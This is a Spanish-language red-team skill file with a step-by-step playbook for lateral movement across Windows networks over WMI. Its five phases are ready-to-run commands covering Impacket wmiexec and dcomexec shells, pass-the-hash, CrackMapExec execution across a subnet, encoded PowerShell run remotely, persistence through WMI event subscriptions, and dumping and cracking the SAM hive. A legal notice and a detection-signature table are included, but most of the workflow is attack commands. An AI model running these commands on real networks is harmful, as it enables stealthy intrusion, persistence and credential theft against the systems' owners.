---
name: realizacion-movimiento-lateral-con-wmiexec
description: Realiza movimiento lateral a través de redes Windows utilizando técnicas
  de ejecución remota basadas en WMI, incluyendo Impacket wmiexec.py, CrackMapExec
  y comandos nativos de WMI para una posexplotación sigilosa durante ejercicios de
  red team.
domain: cybersecurity
subdomain: red-teaming
tags:
- red-team
- movimiento-lateral
- wmiexec
- wmi
- posexplotacion
- impacket
- windows
d3fend_techniques:
- Executable Denylisting
- Execution Isolation
- Application Protocol Command Analysis
- Network Isolation
- Network Traffic Analysis
nist_csf:
- ID.RA-01
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1595
- T1190
- T1059
- T1078
- T1021
---
# Realización de Movimiento Lateral con WMIExec

> **Aviso Legal:** Esta habilidad está destinada únicamente a pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no sean de tu propiedad o para los que no tengas permiso por escrito para probar es ilegal y puede infringir las leyes sobre delitos informáticos.

## Descripción General

WMI (Windows Management Instrumentation) es un marco legítimo de administración de Windows del que abusan los equipos de red team para el movimiento lateral porque proporciona ejecución remota de comandos sin desplegar servicios adicionales ni dejar artefactos obvios como PsExec. `wmiexec.py` de Impacket crea un shell semiinteractivo sobre WMI ejecutando comandos mediante `Win32_Process.Create` y leyendo la salida a través de archivos temporales en el recurso compartido `ADMIN$`. A diferencia de PsExec, WMIExec no instala un servicio en el objetivo, lo que lo hace más sigiloso y menos propenso a activar alertas de seguridad. El movimiento lateral basado en WMI corresponde a MITRE ATT&CK T1047 (Windows Management Instrumentation) y es utilizado por actores de amenazas como APT29, APT32 y Lazarus Group.

## Cuándo Usar

- Al realizar evaluaciones de seguridad que impliquen movimiento lateral con wmiexec
- Al seguir procedimientos de respuesta a incidentes para eventos de seguridad relacionados
- Al realizar pruebas de seguridad o actividades de auditoría programadas
- Al validar controles de seguridad mediante pruebas prácticas

## Requisitos Previos

- Familiaridad con conceptos y herramientas de red teaming
- Acceso a un entorno de pruebas o laboratorio para una ejecución segura
- Python 3.8+ con las dependencias requeridas instaladas
- Autorización adecuada para cualquier actividad de prueba

## Objetivos

- Ejecutar comandos remotos en objetivos Windows utilizando técnicas basadas en WMI
- Establecer shells semiinteractivos mediante Impacket `wmiexec.py`
- Realizar movimiento lateral con Pass-the-Hash usando WMI
- Usar CrackMapExec para ejecución de comandos WMI en múltiples objetivos
- Ejecutar comandos nativos de WMI en PowerShell para movimiento lateral sin archivos
- Encadenar WMI con la recolección de credenciales para acceso a toda la red

## Mapeo a MITRE ATT&CK

- **T1047** - Windows Management Instrumentation
- **T1021.003** - Remote Services: Distributed Component Object Model (DCOM)
- **T1550.002** - Use Alternate Authentication Material: Pass the Hash
- **T1059.001** - Command and Scripting Interpreter: PowerShell
- **T1570** - Lateral Tool Transfer

## Flujo de Trabajo

### Fase 1: WMIExec con Impacket
1. Ejecutar un shell semiinteractivo con credenciales:
   ```bash
   # With cleartext password
   wmiexec.py domain.local/admin:'Password123'@10.10.10.50

   # With NT hash (Pass-the-Hash)
   wmiexec.py -hashes :a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4 domain.local/admin@10.10.10.50

   # With Kerberos ticket
   export KRB5CCNAME=admin.ccache
   wmiexec.py -k -no-pass domain.local/admin@TARGET01.domain.local

   # Execute specific command (non-interactive)
   wmiexec.py domain.local/admin:'Password123'@10.10.10.50 "ipconfig /all"
   ```
2. Ejecutar comandos sin archivo de salida (más sigiloso usando DCOM):
   ```bash
   # Using dcomexec.py as alternative (MMC20.Application DCOM object)
   dcomexec.py -object MMC20 domain.local/admin:'Password123'@10.10.10.50

   # Using ShellWindows DCOM object
   dcomexec.py -object ShellWindows domain.local/admin:'Password123'@10.10.10.50
   ```

### Fase 2: Ejecución en Múltiples Objetivos con CrackMapExec
1. Ejecutar comandos en múltiples objetivos:
   ```bash
   # Execute single command on subnet
   crackmapexec wmi 10.10.10.0/24 -u admin -p 'Password123' -x "whoami"

   # Execute with hash
   crackmapexec wmi 10.10.10.0/24 -u admin -H a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4 -x "ipconfig"

   # Execute PowerShell command
   crackmapexec wmi 10.10.10.0/24 -u admin -p 'Password123' -X "Get-Process"

   # Check local admin access via WMI
   crackmapexec wmi 10.10.10.0/24 -u admin -p 'Password123'
   ```

### Fase 3: Comandos Nativos de WMI (Windows)
1. Ejecutar comandos remotos usando herramientas integradas de WMI en Windows:
   ```powershell
   # Using wmic.exe (deprecated but still available)
   wmic /node:10.10.10.50 /user:domain\admin /password:Password123 process call create "cmd.exe /c whoami > C:\temp\out.txt"

   # Using PowerShell Invoke-WmiMethod
   $cred = Get-Credential
   Invoke-WmiMethod -Class Win32_Process -Name Create -ComputerName 10.10.10.50 `
     -Credential $cred -ArgumentList "cmd.exe /c ipconfig > C:\temp\output.txt"

   # Using CIM sessions (modern replacement for WMI)
   $session = New-CimSession -ComputerName 10.10.10.50 -Credential $cred
   Invoke-CimMethod -CimSession $session -ClassName Win32_Process `
     -MethodName Create -Arguments @{CommandLine="cmd.exe /c whoami"}
   ```
2. Ejecución de PowerShell sin archivos a través de WMI:
   ```powershell
   # Execute encoded PowerShell command remotely
   $cmd = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Get-Process | Out-File C:\temp\procs.txt'))
   Invoke-WmiMethod -Class Win32_Process -Name Create -ComputerName 10.10.10.50 `
     -Credential $cred -ArgumentList "powershell.exe -enc $cmd"
   ```

### Fase 4: Persistencia Basada en WMI
1. Crear suscripciones a eventos WMI para persistencia:
   ```powershell
   # Create WMI event subscription (command runs on every logon)
   $filter = Set-WmiInstance -Namespace "root\subscription" -Class __EventFilter `
     -Arguments @{Name="PersistFilter"; EventNamespace="root\cimv2";
                  QueryLanguage="WQL"; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"}

   $consumer = Set-WmiInstance -Namespace "root\subscription" -Class CommandLineEventConsumer `
     -Arguments @{Name="PersistConsumer"; CommandLineTemplate="cmd.exe /c <payload>"}

   Set-WmiInstance -Namespace "root\subscription" -Class __FilterToConsumerBinding `
     -Arguments @{Filter=$filter; Consumer=$consumer}
   ```

### Fase 5: Encadenamiento con Recolección de Credenciales
1. Usar WMI para la extracción remota de credenciales:
   ```bash
   # Dump SAM hashes via WMI + reg save
   wmiexec.py domain.local/admin:'Password123'@10.10.10.50 "reg save HKLM\SAM C:\temp\sam && reg save HKLM\SYSTEM C:\temp\system"

   # Download saved hives
   smbclient.py domain.local/admin:'Password123'@10.10.10.50
   > get C:\temp\sam
   > get C:\temp\system

   # Extract hashes from saved hives
   secretsdump.py -sam sam -system system LOCAL
   ```

## Herramientas y Recursos

| Herramienta | Propósito | Plataforma |
|-------------|-----------|------------|
| wmiexec.py | Shell WMI semiinteractivo (Impacket) | Linux (Python) |
| dcomexec.py | Ejecución remota basada en DCOM (Impacket) | Linux (Python) |
| CrackMapExec | Ejecución WMI en múltiples objetivos | Linux (Python) |
| wmic.exe | Herramienta nativa de línea de comandos WMI en Windows | Windows |
| PowerShell CIM | Cmdlets modernos de WMI | Windows |
| SharpWMI | Herramienta de ejecución WMI en .NET | Windows (.NET) |

## Comparación de Métodos de Ejecución WMI

| Método | Servicio Creado | Método de Salida | Nivel de Sigilo |
|--------|-----------------|------------------|-----------------|
| wmiexec.py | No | Archivo temporal en ADMIN$ | Medio |
| dcomexec.py | No | Archivo temporal en ADMIN$ | Medio-Alto |
| wmic.exe | No | Ninguno (a ciegas) o redirección | Medio |
| PowerShell WMI | No | Ninguno (a ciegas) o redirección | Alto |
| PsExec (comparación) | Sí | Tubería de salida del servicio | Bajo |

## Firmas de Detección

| Indicador | Método de Detección |
|-----------|---------------------|
| Llamadas WMI `Win32_Process.Create` | Evento 4688 (creación de procesos) con proceso padre WMI |
| Archivos temporales de salida WMI en `ADMIN$` | Monitoreo de archivos en el recurso compartido `ADMIN$` en busca de archivos temporales |
| Conexiones WMI remotas (DCOM/135) | Monitoreo de red para tráfico DCOM hacia estaciones de trabajo |
| `WmiPrvSE.exe` generando `cmd.exe`/`powershell.exe` | Análisis del árbol de procesos con EDR |
| Eventos 5857/5860/5861 | Registros de actividad WMI en `Microsoft-Windows-WMI-Activity` |

## Criterios de Validación

- [ ] Shell WMIExec establecido en el objetivo remoto
- [ ] Ejecución de Pass-the-Hash validada a través de WMI
- [ ] Ejecución de comandos en múltiples objetivos mediante CrackMapExec WMI
- [ ] Comandos nativos de PowerShell WMI ejecutados remotamente
- [ ] Recolección de credenciales realizada mediante cadena de ejecución WMI
- [ ] Sin artefactos de creación de servicios en los sistemas objetivo
- [ ] Evidencia documentada con salidas de comandos y capturas de pantalla
